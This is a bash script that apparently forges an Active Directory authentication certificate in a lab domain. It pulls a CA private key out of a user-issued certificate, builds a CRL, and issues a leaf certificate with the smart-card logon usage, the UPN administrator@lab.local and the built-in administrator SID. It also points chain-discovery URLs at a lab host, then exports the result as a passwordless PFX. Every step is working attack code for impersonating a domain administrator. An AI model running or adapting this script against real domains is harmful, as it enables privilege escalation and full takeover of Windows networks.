#!/bin/bash
# h1-aia-test.sh - forge a leaf from the H1 CA with HTTP AIA + CDP so the DC
# can discover the intermediate during chain building.
set -e
cd /tmp/h1
rm -rf websrv; mkdir -p websrv
W=/tmp/h1/websrv

# CA key + cert from the issued H1 certificate
openssl pkcs12 -in alice-h1-noeku.pfx -nodes -passin pass: -out h1ca.pem 2>/dev/null
openssl x509 -in h1ca.pem -out $W/h1ca.crt
openssl pkey -in h1ca.pem -out h1ca.key 2>/dev/null || openssl rsa -in h1ca.pem -out h1ca.key 2>/dev/null

# minimal CA database for a CRL signed by the H1 CA
rm -rf ca; mkdir -p ca/newcerts; touch ca/index.txt; echo 1000 > ca/serial
cat > ca/openssl.cnf <<EOF
[ ca ]
default_ca = H1CA
[ H1CA ]
dir = /tmp/h1/ca
database = \$dir/index.txt
new_certs_dir = \$dir/newcerts
certificate = /tmp/h1/websrv/h1ca.crt
private_key = /tmp/h1/h1ca.key
serial = \$dir/serial
default_md = sha256
policy = pol
default_crl_days = 3650
[ pol ]
commonName = optional
EOF
openssl ca -config ca/openssl.cnf -gencrl -out $W/h1ca.crl -batch 2>&1 | tail -2
openssl crl -in $W/h1ca.crl -noout -issuer -lastupdate -nextupdate

# forged leaf with AIA + CDP over HTTP
cat > leaf.ext <<'EOF'
basicConstraints=critical,CA:FALSE
keyUsage=critical,digitalSignature
extendedKeyUsage=clientAuth,1.3.6.1.4.1.311.20.2.2
subjectAltName=otherName:1.3.6.1.4.1.311.20.2.3;UTF8:administrator@lab.local,otherName:1.3.6.1.4.1.311.25.1;UTF8:S-1-5-21-1111111111-2222222222-3333333333-500
authorityInfoAccess=caIssuers;URI:http://10.0.0.50:8080/h1ca.crt
crlDistributionPoints=URI:http://10.0.0.50:8080/h1ca.crl
EOF
openssl req -new -newkey rsa:2048 -nodes -keyout leaf.key -subj "/CN=administrator" -out leaf.csr 2>/dev/null
openssl x509 -req -in leaf.csr -CA $W/h1ca.crt -CAkey h1ca.key -CAcreateserial -days 365 -extfile leaf.ext -out leaf.crt 2>&1 | tail -1
openssl x509 -in leaf.crt -noout -subject -issuer -ext subjectAltName,authorityInfoAccess,crlDistributionPoints,extendedKeyUsage
openssl pkcs12 -export -inkey leaf.key -in leaf.crt -out forged-aia.pfx -passout pass: 2>/dev/null
ls -l forged-aia.pfx $W/
